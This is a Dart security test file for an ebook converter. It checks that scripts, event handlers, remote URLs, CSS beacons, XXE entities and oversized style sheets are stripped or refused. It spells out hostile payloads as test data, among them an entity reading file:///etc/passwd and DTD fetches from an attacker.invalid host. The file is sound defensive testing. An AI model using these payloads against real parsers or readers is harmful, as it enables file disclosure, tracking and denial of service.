// Sanitisation by construction (add-companion-texts task 2.4; design D4
// "Scripts, frames, objects, forms, remote URLs and event attributes are
// dropped at conversion, so the model cannot express them"; spec "Ebook
// content is never executed or fetched"). Each test converts hostile input
// and asserts over the WHOLE resulting model.
@Tags(['security'])
@Timeout(Duration(seconds: 30))
library;

import 'dart:io';

import 'package:golpo_core/golpo_core.dart';
import 'package:test/test.dart';

import '../support/epub_convert_support.dart';
import '../support/epub_hostile_corpus.dart';
import '../support/model_walk.dart';
import '../support/text_reader_fixtures.dart';

const _context = XhtmlDocumentContext(
  path: 'OEBPS/c1.xhtml',
  chapterId: 'c1',
  chapterIdOfPath: {'OEBPS/c1.xhtml': 'c1'},
  imageOfPath: {'OEBPS/ok.png': 'img/ok.png'},
);

/// Every hostile construct, each carrying a marker that must not survive.
/// The visible text around them is "Visible N".
const _hostile = <String, String>{
  'script': '<script>EVIL_SCRIPT()</script>',
  'script in a namespace':
      '<x:script xmlns:x="urn:x">EVIL_NS_SCRIPT</x:script>',
  'CDATA script': '<script><![CDATA[EVIL_CDATA]]></script>',
  'style': '<style>p { background: url(EVIL_STYLE) }</style>',
  'noscript': '<noscript><img src="EVIL_NOSCRIPT.png"/></noscript>',
  'template': '<template><p>EVIL_TEMPLATE</p></template>',
  'iframe':
      '<iframe src="https://EVIL_IFRAME.example/">EVIL_IFRAME_TEXT</iframe>',
  'frameset': '<frameset><frame src="EVIL_FRAME.html"/></frameset>',
  'object': '<object data="EVIL_OBJECT.swf"><param name="m" value="EVIL_PARAM"/>EVIL_OBJECT_TEXT</object>',
  'embed': '<embed src="EVIL_EMBED.swf"/>',
  'applet': '<applet code="EVIL_APPLET">EVIL_APPLET_TEXT</applet>',
  'form':
      '<form action="https://EVIL_FORM.example/"><input name="EVIL_INPUT" value="EVIL_VALUE"/>'
      '<button>EVIL_BUTTON</button><select><option>EVIL_OPTION</option></select>'
      '<textarea>EVIL_TEXTAREA</textarea><fieldset><legend>EVIL_LEGEND</legend></fieldset></form>',
  'input outside a form': '<input type="password" value="EVIL_LONE_INPUT"/>',
  'audio': '<audio src="EVIL_AUDIO.mp3"><source src="EVIL_SOURCE.mp3"/>EVIL_AUDIO_TEXT</audio>',
  'video': '<video src="EVIL_VIDEO.mp4" poster="EVIL_POSTER.png"><track src="EVIL_TRACK.vtt"/>EVIL_VIDEO_TEXT</video>',
  'canvas': '<canvas>EVIL_CANVAS</canvas>',
  'image map': '<map name="m"><area href="javascript:EVIL_AREA()"/></map>',
  'svg':
      '<svg xmlns="http://www.w3.org/2000/svg"><script>EVIL_SVG_SCRIPT</script>'
      '<text onclick="EVIL_SVG_HANDLER">EVIL_SVG_TEXT</text>'
      '<foreignObject><p>EVIL_FOREIGN</p></foreignObject>'
      '<image href="https://EVIL_SVG_IMAGE.example/x.png"/></svg>',
  'MathML': '<math><mi>EVIL_MATH</mi><annotation-xml><p>EVIL_ANNOT</p></annotation-xml></math>',
  'event attributes':
      '<p onclick="EVIL_ONCLICK()" onload="EVIL_ONLOAD()" '
      'onmouseover="EVIL_HOVER()">Visible handler</p>',
  'style attribute':
      '<p style="background:url(EVIL_STYLE_ATTR)">Visible styled</p>',
  'javascript link': '<a href="javascript:EVIL_JS()">Visible js</a>',
  'vbscript link': '<a href="vbscript:EVIL_VB">Visible vb</a>',
  'data link':
      '<a href="data:text/html;base64,EVIL_DATA_LINK">Visible data</a>',
  'file link': '<a href="file:///EVIL_FILE_LINK">Visible file</a>',
  'custom scheme link': '<a href="intent://EVIL_INTENT">Visible intent</a>',
  'protocol-relative link':
      '<a href="//EVIL_RELATIVE.example/">Visible rel</a>',
  'spaced javascript link':
      '<a href=" javascript:EVIL_SPACED()">Visible spaced</a>',
  'remote image': '<img src="https://tracker.example/EVIL_PIXEL.gif" alt="EVIL_PIXEL_ALT"/>',
  'data image':
      '<img src="data:image/png;base64,EVIL_DATA_IMAGE" alt="EVIL_DATA_ALT"/>',
  'file image': '<img src="file:///EVIL_FILE_IMAGE" alt="EVIL_FILE_ALT"/>',
  'srcset image': '<img srcset="https://EVIL_SRCSET.example/a.png 2x" alt="EVIL_SRCSET_ALT"/>',
  'picture source': '<picture><source srcset="https://EVIL_PICTURE.example/a.png"/></picture>',
  'image outside the manifest':
      '<img src="EVIL_NOT_MANIFEST.png" alt="EVIL_NM_ALT"/>',
  'base': '<base href="https://EVIL_BASE.example/"/>',
  'meta refresh': '<meta http-equiv="refresh" content="0;url=https://EVIL_REFRESH.example/"/>',
  'link element':
      '<link rel="stylesheet" href="https://EVIL_CSS.example/a.css"/>',
  'dialog': '<dialog open="">EVIL_DIALOG</dialog>',
  'progress and meter':
      '<progress>EVIL_PROGRESS</progress><meter>EVIL_METER</meter>',
  'epub:switch case':
      '<epub:switch><epub:case required-namespace="x">EVIL_CASE</epub:case>'
      '<epub:default>Visible default</epub:default></epub:switch>',
};

String _document() {
  final body = StringBuffer();
  var n = 0;
  for (final payload in _hostile.values) {
    body.write('<p>Visible ${n++}</p><div>$payload</div>');
  }
  return '<?xml version="1.0" encoding="UTF-8"?>'
      '<html xmlns="http://www.w3.org/1999/xhtml" '
      'xmlns:epub="http://www.idpf.org/2007/ops">'
      '<head><title>EVIL_TITLE</title><script src="EVIL_HEAD_SCRIPT.js"/>'
      '<meta http-equiv="refresh" content="0;url=EVIL_HEAD_REFRESH"/>'
      '<base href="https://EVIL_HEAD_BASE.example/"/>'
      '<style>EVIL_HEAD_STYLE</style></head>'
      '<body onload="EVIL_BODY_ONLOAD()">$body'
      '<p>An <a href="https://example.org/page" onclick="EVIL_LINK_HANDLER()">'
      'outside page</a> and <img src="ok.png" alt="Fine" onerror="EVIL_ONERROR()"/></p>'
      '</body></html>';
}

/// The model may name only these kinds of URL-like values.
void _expectOnlyAllowedUrls(List<TextBlock> blocks) {
  for (final t in modelTargets(blocks)) {
    if (t is ExternalLinkTarget) {
      final uri = Uri.parse(t.url);
      expect(['http', 'https'], contains(uri.scheme), reason: t.url);
      expect(uri.host, isNotEmpty, reason: t.url);
    }
  }
  for (final b in modelBlocks(blocks)) {
    if (b is TextImageBlock) {
      expect(TextImageBlock.isSafePath(b.path), isTrue, reason: b.path);
    }
    // Layout is enums and small steps, never a length or a string (2.25).
    final l = b.layout;
    for (final n in [l.indentSteps, l.marginStartSteps, l.marginEndSteps]) {
      expect(n, inInclusiveRange(0, BlockLayout.maxIndentSteps));
    }
    for (final n in [l.spacingBeforeSteps, l.spacingAfterSteps]) {
      expect(n, inInclusiveRange(0, BlockLayout.maxSpacingSteps));
    }
  }
  final urlLike = RegExp(r'[A-Za-z][A-Za-z0-9+.\-]*:/|javascript:|data:|file:');
  final allowed = {
    for (final t in modelTargets(blocks))
      if (t is ExternalLinkTarget) t.url,
  };
  for (final s in modelStrings(blocks)) {
    if (allowed.contains(s)) continue;
    expect(urlLike.hasMatch(s), isFalse, reason: 'URL-like value "$s"');
  }
}

void _expectNoMarker(List<TextBlock> blocks) {
  for (final s in modelStrings(blocks)) {
    expect(s, isNot(contains('EVIL')), reason: 'survived: "$s"');
  }
}

/// Any attempt to open an HTTP client fails the test.
final class _NoNetwork extends HttpOverrides {
  int attempts = 0;

  @override
  HttpClient createHttpClient(SecurityContext? context) {
    attempts++;
    throw StateError('network access attempted');
  }
}

String _xmlAttribute(String v) => v
    .replaceAll('&', '&amp;')
    .replaceAll('"', '&quot;')
    .replaceAll('<', '&lt;');

/// Hostile style sheets (task 2.23): every one carries EVIL markers and a
/// `url(http://...)` beacon.
Map<String, String> _hostileSheets() {
  const props = [
    'background',
    'background-image',
    'list-style-image',
    'content',
    'cursor',
    'border-image',
    'src',
    'font-style',
    'font-weight',
    'text-align',
    'text-indent',
    'margin',
    'margin-left',
    'margin-top',
    'vertical-align',
    'display',
    'visibility',
    'width',
    'behavior',
    '-moz-binding',
  ];
  final beacon = StringBuffer();
  for (final p in props) {
    beacon.write('.p{$p:url(http://EVIL_BEACON.example/$p.png)} ');
    beacon.write('.p{$p:url("https://EVIL_BEACON.example/$p.png") italic} ');
  }
  final nested = '${'@media screen{' * 5000}.p{font-style:italic}';
  return {
    'url beacons in every property': beacon.toString(),
    'remote import':
        '@import url(http://EVIL_IMPORT.example/a.css); '
        '@import "https://EVIL_IMPORT.example/b.css"; '
        '@import "//EVIL_IMPORT.example/c.css"; '
        '@import "file:///EVIL_FILE.css"; .p{font-weight:bold}',
    'expression': '.p{width:expression(EVIL_EXPR()); font-style:italic}',
    'content':
        '.p::before{content:"EVIL_CONTENT"} .p{content:"EVIL_CONTENT2"} '
        '.p:after{content:url(http://EVIL_CONTENT.example/x)}',
    'font-face': '@font-face{font-family:EVIL_FONT;src:url(http://EVIL_FONT.example/f.woff)}',
    'escapes':
        r'.p{background:\75rl(http://EVIL_ESC.example/x)} .p{color:\72ed}',
    'unterminated string': '.p{font-family:"EVIL_STRING; font-style:italic}',
    'unterminated comment': '.p{font-style:italic} /* EVIL_COMMENT',
    'unterminated url': '.p{background:url(http://EVIL_URL.example/x',
    '5 MiB sheet': '.p{font-style:italic}${' ' * (5 * 1024 * 1024)}',
    '100000 selectors':
        '${List.generate(100000, (i) => '.s$i').join(',')}{font-weight:bold}',
    '100000 rules': List.generate(100000, (i) => '.s$i{margin:0}').join(),
    'deeply nested blocks': nested,
    'deeply nested braces': '{' * 200000,
  };
}

void main() {
  group('hostile style sheets', () {
    final sheets = _hostileSheets();
    for (final MapEntry(key: what, value: css) in sheets.entries) {
      for (final where in ['linked', 'style element', 'style attribute']) {
        test('$what, $where: nothing survives and nothing is fetched', () {
          final net = _NoNetwork();
          final read = <String>[];
          final book = CssBook(
            readSheet: (path) {
              read.add(path);
              return path == 'OEBPS/hostile.css' ? css : null;
            },
          );
          final head = switch (where) {
            'linked' => '<link rel="stylesheet" href="hostile.css"/>',
            'style element' => '<style>$css</style>',
            _ => '',
          };
          final attr = where == 'style attribute'
              ? ' style="${_xmlAttribute(css.length > 4000 ? css.substring(0, 4000) : css)}"'
              : '';
          final source =
              '<html xmlns="http://www.w3.org/1999/xhtml"><head>$head</head>'
              '<body><p class="p"$attr>Visible text</p>'
              '<p><a href="https://example.org/ok">link</a></p></body></html>';
          final r = HttpOverrides.runWithHttpOverrides(
            () => convertXhtml(
              source,
              XhtmlDocumentContext(
                path: 'OEBPS/c1.xhtml',
                chapterId: 'c1',
                styles: book,
              ),
            ),
            net,
          );
          expect(net.attempts, 0);
          // Only the one local sheet was ever asked for.
          expect(read.toSet().difference({'OEBPS/hostile.css'}), isEmpty);
          _expectNoMarker(r.blocks);
          _expectOnlyAllowedUrls(r.blocks);
          expect(
            modelStrings(r.blocks).any((s) => s.contains('EVIL')),
            isFalse,
          );
          expect(r.blocks.first.plainText, 'Visible text');
        });
      }
    }

    test('an EPUB with a hostile linked sheet converts and reads only its '
        'staging directory', () async {
      final epub = await convertEpubBytes(
        epubWithChapters(
          {
            'c1':
                '<html xmlns="http://www.w3.org/1999/xhtml"><head>'
                '<link rel="stylesheet" href="s.css"/>'
                '<link rel="stylesheet" href="https://EVIL_LINK.example/x.css"/>'
                '</head><body><p class="p">Visible text</p></body></html>',
          },
          stylesheets: {'s.css': _hostileSheets().values.first},
        ),
      );
      final chapter = convertedChapters(epub).single;
      _expectNoMarker(chapter.blocks);
      _expectOnlyAllowedUrls(chapter.blocks);
      expect(chapter.blocks.single.plainText, 'Visible text');
      for (final r in epub.contentReads) {
        expect(r.startsWith(epub.stagingDirectory), isTrue, reason: r);
      }
    });
  });

  group('a hostile content document', () {
    late XhtmlConversion result;
    setUpAll(() => result = convertXhtml(_document(), _context));

    test('no string of any hostile payload survives anywhere in the model', () {
      _expectNoMarker(result.blocks);
    });

    test('the only URL-like values are allowed external links', () {
      _expectOnlyAllowedUrls(result.blocks);
      expect(
        modelTargets(result.blocks)
            .whereType<ExternalLinkTarget>()
            .map((t) => t.url),
        ['https://example.org/page'],
      );
    });

    test('the visible text around every payload is kept', () {
      final text = result.blocks.map((b) => b.plainText).join('\n');
      for (var n = 0; n < _hostile.length; n++) {
        expect(text, contains('Visible $n'));
      }
      for (final kept in [
        'Visible handler',
        'Visible styled',
        'Visible js',
        'Visible default',
        'outside page',
      ]) {
        expect(text, contains(kept));
      }
      expect(
        modelBlocks(result.blocks).whereType<TextImageBlock>().single,
        const TextImageBlock(path: 'img/ok.png', altText: 'Fine'),
      );
      expect(result.imagePaths, ['OEBPS/ok.png']);
    });

    for (final MapEntry(key: what, value: payload) in _hostile.entries) {
      test('$what alone leaves nothing hostile', () {
        final r = convertXhtml(
          '<html xmlns="http://www.w3.org/1999/xhtml" '
          'xmlns:epub="http://www.idpf.org/2007/ops"><body>$payload</body></html>',
          _context,
        );
        _expectNoMarker(r.blocks);
        _expectOnlyAllowedUrls(r.blocks);
      });
    }

    test('the same payloads in a document that is not well formed', () {
      final broken =
          '${_document().replaceFirst('</body></html>', '')}<p>open<br>';
      final r = convertXhtml(broken, _context);
      expect(r.repairs, greaterThan(0));
      _expectNoMarker(r.blocks);
      _expectOnlyAllowedUrls(r.blocks);
    });
  });

  group('hostile EPUBs', () {
    test('the scripted sample keeps its text and loses the script, handler '
        'and remote image', () async {
      final epub = await convertEpubBytes(scriptedEpub());
      final chapter = convertedChapters(epub).single;
      final strings = modelStrings(chapter.blocks).join('\n');
      expect(strings, isNot(contains('steal')));
      expect(strings, isNot(contains('tracker.example')));
      expect(strings, contains('Visible text stays.'));
      expect(modelBlocks(chapter.blocks).whereType<TextImageBlock>(), isEmpty);
      _expectOnlyAllowedUrls(chapter.blocks);
    });

    for (final MapEntry(key: what, value: xml) in {
      'recursive entities': recursiveEntitiesChapter,
      'an external entity':
          '<?xml version="1.0"?>\n'
          '<!DOCTYPE html [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>\n'
          '<html><body><p>&xxe;</p></body></html>',
      'a parameter entity':
          '<!DOCTYPE html [ <!ENTITY % p SYSTEM "http://attacker.invalid/p"> %p; ]>\n'
          '<html><body><p>x</p></body></html>',
    }.entries) {
      test('$what in a chapter refuses the book as corrupt', () async {
        final epub = await convertEpubBytes(epubWithChapters({'c': xml}));
        final r = epub.result;
        expect(r, isA<EpubContentRefused>());
        r as EpubContentRefused;
        expect(r.problem, EpubPackageProblem.xmlDeclarations);
        expect(r.reason, TextRefusal.corrupt);
      });
    }

    test('a remote DTD in a chapter is skipped; nothing outside staging is '
        'read', () async {
      final secret = File(
        '${Directory.systemTemp.createTempSync('golpo_secret').path}/s.dtd',
      )..writeAsStringSync('<!ENTITY xxe "LEAKED">');
      try {
        final epub = await convertEpubBytes(
          epubWithChapters({
            'c':
                '<!DOCTYPE html SYSTEM "file://${secret.path}">'
                '<html><body><p>Kept &xxe;</p></body></html>',
            'd':
                '<!DOCTYPE html SYSTEM "http://attacker.invalid/evil.dtd">'
                '<html><body><p>Also kept</p></body></html>',
          }),
        );
        final chapters = convertedChapters(epub);
        expect(chapters.map((c) => c.blocks.single.plainText), [
          'Kept &xxe;',
          'Also kept',
        ]);
        for (final r in epub.contentReads) {
          expect(r.startsWith(epub.stagingDirectory), isTrue, reason: r);
        }
      } finally {
        secret.parent.deleteSync(recursive: true);
      }
    });

    test('the hostile corpus book converts with no path read outside '
        'staging', () async {
      final epub = await convertEpubBytes(minimalEpub());
      expect(convertedChapters(epub).single.blocks, isNotEmpty);
      for (final r in epub.contentReads) {
        expect(r.startsWith(epub.stagingDirectory), isTrue, reason: r);
      }
    });
  });
}
